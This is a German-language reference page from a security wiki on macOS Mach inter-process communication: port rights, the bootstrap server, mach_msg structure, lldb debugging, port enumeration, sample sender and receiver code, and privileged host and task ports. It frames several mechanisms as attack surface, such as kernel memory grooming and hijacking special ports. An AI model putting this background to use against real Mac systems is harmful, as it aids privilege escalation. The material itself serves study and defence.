# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Interprozesskommunikation

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Mach-Nachrichten über Ports

### <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Mach verwendet **Tasks** als **kleinste Einheit** für die gemeinsame Nutzung von Ressourcen, und jeder Task kann **mehrere Threads** enthalten. Diese **Tasks und Threads werden 1:1 auf POSIX-Prozesse und -Threads abgebildet**.

Die Kommunikation zwischen Tasks erfolgt über Mach Inter-Process Communication (IPC) mithilfe unidirektionaler Kommunikationskanäle. **Nachrichten werden zwischen Ports übertragen**, die als eine Art vom Kernel verwaltete **Nachrichtenwarteschlangen** fungieren.

Ein **Port** ist das **grundlegende** Element von Mach IPC. Er kann verwendet werden, um **Nachrichten zu senden und zu empfangen**.

Jeder Prozess hat eine **IPC-Tabelle**; darin lassen sich die **Mach-Ports des Prozesses** finden. Der Name eines Mach-Ports ist tatsächlich eine Zahl (ein Zeiger auf das Kernel-Objekt).

Ein Prozess kann auch einen Portnamen zusammen mit bestimmten Rechten **an einen anderen Task** senden. Der Kernel sorgt dann dafür, dass dieser Eintrag in der **IPC-Tabelle des anderen Tasks** erscheint.

### <span class="translation-source-anchor" id="port-rights"></span>Port-Rechte

Port-Rechte, die festlegen, welche Operationen ein Task ausführen kann, sind für diese Kommunikation entscheidend. Die möglichen **Port-Rechte** sind ([Definitionen von hier](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Empfangsrecht**, das den Empfang von Nachrichten ermöglicht, die an den Port gesendet werden. Mach-Ports sind MPSC-Warteschlangen (Multiple-Producer, Single-Consumer). Das bedeutet, dass es im gesamten System für jeden Port immer nur **ein Empfangsrecht** geben kann (anders als bei Pipes, bei denen mehrere Prozesse jeweils einen Dateideskriptor für das Leseende derselben Pipe besitzen können).
  - Eine **Task mit dem Empfangs**recht kann Nachrichten empfangen und **Senderechte erstellen**, mit denen sie Nachrichten senden kann. Ursprünglich hat nur die **eigene Task das Empfangsrecht für ihren Por**t.
  - Wenn der Inhaber des Empfangsrechts **stirbt** oder es aufhebt, wird das **Senderecht nutzlos (Dead Name).**
- **Senderecht**, das das Senden von Nachrichten an den Port ermöglicht.
  - Das Senderecht kann **geklont** werden. Eine Task, die ein Senderecht besitzt, kann es also klonen und **einer dritten Task gewähren**.
  - Beachte, dass **Port-Rechte** auch über Mach-Nachrichten **weitergegeben** werden können.
- **Einmaliges Senderecht**, das das Senden einer Nachricht an den Port ermöglicht und danach verschwindet.
  - Dieses Recht kann **nicht** **geklont**, aber **verschoben** werden.
- **Port-Set-Recht**, das eine _Port-Menge_ statt eines einzelnen Ports bezeichnet. Beim Entnehmen einer Nachricht aus einer Port-Menge wird eine Nachricht aus einem der darin enthaltenen Ports entnommen. Port-Mengen können verwendet werden, um gleichzeitig auf mehreren Ports zu lauschen, ganz ähnlich wie `select`/`poll`/`epoll`/`kqueue` in Unix.
- **Dead name**, das kein eigentliches Portrecht ist, sondern lediglich ein Platzhalter. Wenn ein Port zerstört wird, werden alle bestehenden Portrechte für diesen Port zu Dead Names.

**Tasks können SEND-Rechte an andere übertragen**, sodass diese Nachrichten zurücksenden können. **SEND-Rechte können auch geklont werden, sodass ein Task das Recht duplizieren und an einen dritten Task weitergeben kann**. Zusammen mit einem Vermittlungsprozess, dem sogenannten **Bootstrap-Server**, ermöglicht dies eine effektive Kommunikation zwischen Tasks.

### <span class="translation-source-anchor" id="file-ports"></span>Datei-Ports

Datei-Ports ermöglichen es, Dateideskriptoren in Mach-Ports einzukapseln (mithilfe von Mach-Portrechten). Es ist möglich, einen `fileport` aus einem gegebenen Dateideskriptor mit `fileport_makeport` und daraus einen Dateideskriptor erstellen aus einem `fileport` mit `fileport_makefd`.

### <span class="translation-source-anchor" id="herstellen-einer-kommunikation"></span><span class="translation-source-anchor" id="establishing-a-communication"></span>Eine Kommunikation herstellen

Wie bereits erwähnt, können Rechte mithilfe von Mach-Nachrichten gesendet werden. Man kann jedoch **kein Recht senden, ohne bereits ein Recht** zum Senden einer Mach-Nachricht zu besitzen. Wie wird also die erste Kommunikation hergestellt?

Dafür wird der **Bootstrap-Server** (**launchd** auf dem Mac) benötigt. Da **jeder ein SEND-Recht für den Bootstrap-Server erhalten kann**, kann man ihn um ein Recht bitten, eine Nachricht an einen anderen Prozess zu senden:

1. Task **A** erstellt einen **neuen Port** und erhält dafür das **RECEIVE-Recht**.
2. Task **A** besitzt das RECEIVE-Recht und **erzeugt ein SEND-Recht für den Port**.
3. Task **A** stellt eine **Verbindung** zum **Bootstrap-Server** her und **sendet ihm das SEND-Recht** für den zuvor erstellten Port.
   - Zur Erinnerung: Jeder kann ein SEND-Recht für den Bootstrap-Server erhalten.
4. Task A sendet ein `bootstrap_register` Nachricht an den Bootstrap-Server, um **den angegebenen Port einem Namen zuzuordnen**, beispielsweise `com.apple.taska`
5. Task **B** interagiert mit dem **Bootstrap-Server**, um einen Bootstrap-**Lookup nach dem Dienstnamen** auszuführen (`bootstrap_lookup`). Damit der Bootstrap-Server antworten kann, sendet Task B ihm innerhalb der Lookup-Nachricht ein **SEND-Recht für einen Port, den Task B zuvor erstellt hat**. Wenn der Lookup erfolgreich ist, **dupliziert der Server das SEND-Recht**, das er von Task A erhalten hat, und **überträgt es an Task B**.
   - Denken Sie daran, dass jeder ein SEND-Recht für den Bootstrap-Server erhalten kann.
6. Mit diesem SEND-Recht kann **Task B** **eine Nachricht** **an Task A** **senden**.
7. Für eine bidirektionale Kommunikation erstellt Task **B** üblicherweise einen neuen Port mit einem **RECEIVE**-Recht und einem **SEND**-Recht und gibt das **SEND-Recht an Task A** weiter, damit Task A Nachrichten an TASK B senden kann (bidirektionale Kommunikation).

Der Bootstrap-Server **kann den von einer Task beanspruchten Dienstnamen nicht authentifizieren**. Das bedeutet, dass sich eine **Task** potenziell **als beliebige System-Task ausgeben** könnte, indem sie beispielsweise fälschlicherweise **den Namen eines Autorisierungsdienstes beansprucht** und dann jede Anfrage genehmigt.

Daher speichert Apple die **Namen der vom System bereitgestellten Dienste** in sicheren Konfigurationsdateien, die sich in **SIP-geschützten** Verzeichnissen befinden: `/System/Library/LaunchDaemons` und `/System/Library/LaunchAgents`. Neben jedem Dienstnamen wird auch die **zugehörige Binärdatei gespeichert**. Der Bootstrap-Server erstellt und hält für jeden dieser Dienstnamen ein **RECEIVE-Recht**.

Bei diesen vordefinierten Diensten läuft der **Lookup-Prozess etwas anders** ab. Wenn ein Dienstname gesucht wird, startet launchd den Dienst dynamisch. Der neue Ablauf sieht wie folgt aus:

- Task **B** initiiert einen Bootstrap-**Lookup** für einen Dienstnamen.
- **launchd** prüft, ob der Task läuft, und **startet** ihn, falls dies nicht der Fall ist.
- Task **A** (der Dienst) führt einen **Bootstrap-Check-in** durch (`bootstrap_check_in()`). Hier erstellt der **bootstrap**-Server ein SEND-Recht, behält es und **überträgt das RECEIVE-Recht an Task A**.
- launchd dupliziert das **SEND-Recht und sendet es an Task B**.
- Task **B** erzeugt einen neuen Port mit einem **RECEIVE**-Recht und einem **SEND**-Recht und gibt das **SEND-Recht an Task A** (den svc), damit dieser Nachrichten an TASK B senden kann (bidirektionale Kommunikation).

Dieser Vorgang gilt jedoch nur für vordefinierte System-Tasks. Nicht-System-Tasks funktionieren weiterhin wie ursprünglich beschrieben, was möglicherweise eine Identitätsvortäuschung ermöglichen könnte.

> [!CAUTION]
> Daher darf launchd niemals abstürzen, da sonst das gesamte System abstürzt.

### <span class="translation-source-anchor" id="eine-mach-message"></span><span class="translation-source-anchor" id="a-mach-message"></span>Eine Mach-Nachricht

[Weitere Informationen finden Sie hier](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Der `mach_msg` Die Funktion, im Wesentlichen ein Systemaufruf, wird zum Senden und Empfangen von Mach-Nachrichten verwendet. Die zu sendende Nachricht muss als erstes Argument übergeben werden. Diese Nachricht muss mit einem `mach_msg_header_t` Struktur, gefolgt vom eigentlichen Nachrichteninhalt. Die Struktur ist wie folgt definiert:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Prozesse mit einem _**Empfangsrecht**_ können Nachrichten über einen Mach-Port empfangen. Den **Absendern** wird dagegen ein _**Senderecht**_ oder ein _**einmaliges Senderecht**_ gewährt. Das einmalige Senderecht erlaubt ausschließlich das Senden einer einzigen Nachricht; danach wird es ungültig.<sup>[[11]](#references)</sup>

Das erste Feld **`msgh_bits`** ist eine Bitmap:

- Das erste Bit (das höchstwertige) gibt an, ob eine Nachricht komplex ist (mehr dazu weiter unten).
- Das 3. und 4. Bit werden vom Kernel verwendet.
- Die **5 niederwertigsten Bits des 2. Bytes** können für **Voucher** verwendet werden: einen weiteren Port-Typ zum Senden von Schlüssel-Wert-Kombinationen.
- Die **5 niederwertigsten Bits des 3. Bytes** können für den **lokalen Port** verwendet werden.
- Die **5 niederwertigsten Bits des 4. Bytes** können für den **entfernten Port** verwendet werden.

Die Typen, die für Voucher sowie lokale und entfernte Ports angegeben werden können, sind (aus [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Beispielsweise kann `MACH_MSG_TYPE_MAKE_SEND_ONCE` verwendet werden, um **anzugeben**, dass für diesen Port ein **Send-once**-**Recht** abgeleitet und übertragen werden soll. Es kann auch `MACH_PORT_NULL` angegeben werden, um zu verhindern, dass der Empfänger antworten kann.

Um eine einfache **bidirektionale Kommunikation** zu ermöglichen, kann ein Prozess im **Nachrichten-Header** von Mach einen **Mach-Port** angeben, der _Antwort-Port_ (**`msgh_local_port`**) genannt wird. Über ihn kann der **Empfänger** der Nachricht **eine Antwort senden**.

> [!TIP]
> Beachte, dass diese Art der bidirektionalen Kommunikation in XPC-Nachrichten verwendet wird, die eine Antwort erwarten (`xpc_connection_send_message_with_reply` und `xpc_connection_send_message_with_reply_sync`). **Üblicherweise werden jedoch unterschiedliche Ports erstellt**, um die bidirektionale Kommunikation wie zuvor beschrieben zu ermöglichen.

Die anderen Felder des Nachrichten-Headers sind:

- `msgh_size`: die Größe des gesamten Pakets.
- `msgh_remote_port`: der Port, über den diese Nachricht gesendet wird.
- `msgh_voucher_port`: [Mach-Voucher](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: die ID dieser Nachricht, die vom Empfänger interpretiert wird.

> [!CAUTION]
> Beachte, dass **Mach-Nachrichten über einen `mach port` gesendet werden**, einen im Mach-Kernel integrierten Kommunikationskanal mit **einem einzigen Empfänger** und **mehreren Sendern**. **Mehrere Prozesse** können **Nachrichten an einen Mach-Port senden**, aber zu jedem Zeitpunkt kann nur **ein einziger Prozess Nachrichten daraus lesen**.

Nachrichten bestehen aus dem **`mach_msg_header_t`**-Header, gefolgt vom **Body** und gegebenenfalls vom **Trailer**. Sie können die Berechtigung erteilen, auf die Nachricht zu antworten. In diesen Fällen muss der Kernel die Nachricht lediglich von einer Task an die andere weiterleiten.

Ein **Trailer** enthält **Informationen, die der Kernel der Nachricht hinzufügt** (der Benutzer kann sie nicht festlegen). Er kann beim Empfang einer Nachricht mit den Flags `MACH_RCV_TRAILER_<trailer_opt>` angefordert werden (es lassen sich unterschiedliche Informationen anfordern).

#### <span class="translation-source-anchor" id="complex-messages"></span>Komplexe Nachrichten

Es gibt jedoch auch **komplexere** Nachrichten, etwa solche, die zusätzliche Port-Rechte übertragen oder Speicher gemeinsam nutzen. Bei ihnen muss der Kernel diese Objekte ebenfalls an den Empfänger übertragen. In diesen Fällen wird das höchstwertige Bit des Headers `msgh_bits` gesetzt.

Die möglichen Deskriptoren, die übertragen werden können, sind in [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) definiert:<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

Bei 32 Bit sind alle Deskriptoren 12 B groß, und der Deskriptortyp steht im 11. Byte. Bei 64 Bit variieren die Größen.

> [!CAUTION]
> Der Kernel kopiert die Deskriptoren von einem Task zum anderen, erstellt aber zuerst **eine Kopie im Kernel-Speicher**. Diese als „Feng Shui“ bekannte Technik wurde bei mehreren Exploits missbraucht, um den **Kernel Daten in seinen eigenen Speicher kopieren zu lassen**: Dazu sendet ein Prozess Deskriptoren an sich selbst. Anschließend kann der Prozess die Nachrichten empfangen (der Kernel gibt sie dann frei).
>
> Es ist auch möglich, **Port-Rechte an einen verwundbaren Prozess zu senden**. Die Port-Rechte erscheinen dann einfach im Prozess (selbst wenn er sie nicht verarbeitet).

### Mac-Ports-APIs

Beachten Sie, dass Ports dem Namespace eines Tasks zugeordnet sind. Um einen Port zu erstellen oder zu suchen, wird daher auch der Task-Namespace abgefragt (mehr dazu unter `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: Einen Port **erstellen**.
  - `mach_port_allocate` kann auch ein **Port-Set** erstellen: ein Empfangsrecht für eine Gruppe von Ports. Beim Empfang einer Nachricht wird angegeben, von welchem Port sie stammt.
- `mach_port_allocate_name`: Den Namen des Ports ändern (standardmäßig eine 32-Bit-Ganzzahl)
- `mach_port_names`: Port-Namen von einem Ziel abrufen
- `mach_port_type`: Rechte eines Tasks an einem Namen abrufen
- `mach_port_rename`: Einen Port umbenennen (wie dup2 für FDs)
- `mach_port_allocate`: Ein neues RECEIVE, PORT_SET oder DEAD_NAME zuweisen
- `mach_port_insert_right`: Ein neues Recht an einem Port erstellen, für den Sie RECEIVE besitzen
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funktionen zum **Senden und Empfangen von Mach-Nachrichten**. Mit der Overwrite-Version lässt sich ein anderer Puffer für den Nachrichtenempfang angeben (die andere Version verwendet denselben Puffer erneut).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msg debuggen

Da die Funktionen **`mach_msg`** und **`mach_msg_overwrite`** zum Senden und Empfangen von Nachrichten verwendet werden, können Sie durch einen Breakpoint auf diesen Funktionen die gesendeten und empfangenen Nachrichten untersuchen.

Beginnen Sie beispielsweise mit dem Debuggen einer beliebigen Anwendung, die Sie debuggen können, da sie **`libSystem.B` lädt, das diese Funktion verwendet**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Um die Argumente von **`mach_msg`** zu ermitteln, prüfen Sie die Register. Dies sind die Argumente (aus [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Die Werte aus den Registries abrufen:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Untersuche den Nachrichten-Header und prüfe dabei das erste Argument:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Diese Art von `mach_msg_bits_t` ist sehr verbreitet, um eine Antwort zu ermöglichen.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Ports enumerieren

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

Der **Name** ist der Standardname, der dem Port zugewiesen wird (beachte, wie er in den ersten 3 Bytes **ansteigt**). Die **`ipc-object`** ist die **verschleierte** eindeutige **Kennung** des Ports.\
Beachte auch, dass Ports, die nur über das Recht **`send`** verfügen, damit **ihren Eigentümer identifizieren** (Portname + pid).\
Beachte außerdem, dass **`+`** verwendet wird, um **andere Tasks anzuzeigen, die mit demselben Port verbunden sind**.

Mit [**procesxp**](https://www.newosxbook.com/tools/procexp.html) lassen sich auch die **registrierten Dienstnamen** anzeigen (SIP muss deaktiviert sein, da `com.apple.system-task-port` benötigt wird):

```
procesp 1 ports
```

Du kannst dieses Tool unter iOS installieren, indem du es von [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Codebeispiel

Beachte, wie der **Sender** einen Port **allokiert**, für den Namen `org.darlinghq.example` ein **Senderecht** erstellt und es an den **Bootstrap-Server** sendet, während der Sender das **Senderecht** für diesen Namen angefordert und es verwendet hat, um **eine Nachricht zu senden**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Privilegierte Ports

Einige spezielle Ports ermöglichen es einem Task, **bestimmte sensible Aktionen auszuführen oder auf bestimmte sensible Daten zuzugreifen**, wenn er über **SEND**-Rechte für sie verfügt. Diese Ports sind aus Sicht eines Angreifers interessant, sowohl wegen ihrer Fähigkeiten als auch wegen der Möglichkeit, **SEND-Rechte zwischen Tasks zu teilen**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Spezielle Host-Ports

Diese Ports werden durch eine Zahl dargestellt.

**SEND**-Rechte können durch Aufruf von **`host_get_special_port`** erlangt werden, **RECEIVE**-Rechte durch Aufruf von **`host_set_special_port`**. Beide Aufrufe erfordern jedoch den Port **`host_priv`**, auf den nur root zugreifen kann. Außerdem konnte root früher **`host_set_special_port`** aufrufen und beliebige Ports übernehmen. So ließ sich beispielsweise die Codesignaturprüfung durch die Übernahme von `HOST_KEXTD_PORT` umgehen (SIP verhindert dies inzwischen).

Sie sind in zwei Gruppen unterteilt: Die **ersten 7 Ports gehören dem Kernel**; Port 1 ist `HOST_PORT`, Port 2 ist `HOST_PRIV_PORT`, Port 3 ist `HOST_IO_MASTER_PORT` und Port 7 ist `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Die Ports **ab** Nummer **8** **gehören System-Daemons**; ihre Deklarationen finden sich in [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Host-Port**: Wenn ein Prozess über **SEND**-Rechte für diesen Port verfügt, kann er durch Aufruf von Routinen wie den folgenden **Informationen** über das **System** abrufen:
  - `host_processor_info`: Prozessorinformationen abrufen
  - `host_info`: Host-Informationen abrufen
  - `host_virtual_physical_table_info`: Virtuelle/physische Seitentabelle (erfordert MACH_VMDEBUG)
  - `host_statistics`: Host-Statistiken abrufen
  - `mach_memory_info`: Speicherlayout des Kernels abrufen
- **Host-Priv-Port**: Ein Prozess mit **SEND**-Rechten für diesen Port kann **privilegierte Aktionen** ausführen, etwa Boot-Daten anzeigen oder versuchen, eine Kernel-Erweiterung zu laden. Der **Prozess muss root sein**, um diese Berechtigung zu erhalten.
  - Um die API **`kext_request`** aufzurufen, sind außerdem weitere Entitlements **`com.apple.private.kext*`** erforderlich, die nur Apple-Binärdateien erhalten.
  - Weitere Routinen, die aufgerufen werden können, sind:
    - `host_get_boot_info`: `machine_boot_info()` abrufen
    - `host_priv_statistics`: Privilegierte Statistiken abrufen
    - `vm_allocate_cpm`: Zusammenhängenden physischen Speicher zuweisen
    - `host_processors`: SEND-Rechte für Host-Prozessoren erhalten
    - `mach_vm_wire`: Speicher resident machen
  - Da **root** auf diese Berechtigung zugreifen kann, könnte root `host_set_[special/exception]_port[s]` aufrufen, um **spezielle Host-Ports oder Exception-Ports zu übernehmen**.

Mit folgendem Befehl lassen sich **alle speziellen Host-Ports anzeigen**:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Spezielle Task-Ports

Diese Ports sind für bekannte Dienste reserviert. Sie können durch Aufruf von `task_[get/set]_special_port` abgerufen oder gesetzt werden. Sie sind in `task_special_ports.h` zu finden:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Von [hier](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[task-self send right]: Der Port, über den diese Task gesteuert wird. Er wird verwendet, um Nachrichten zu senden, die sich auf die Task auswirken. Dies ist der von **mach_task_self (siehe Task-Ports unten)** zurückgegebene Port.
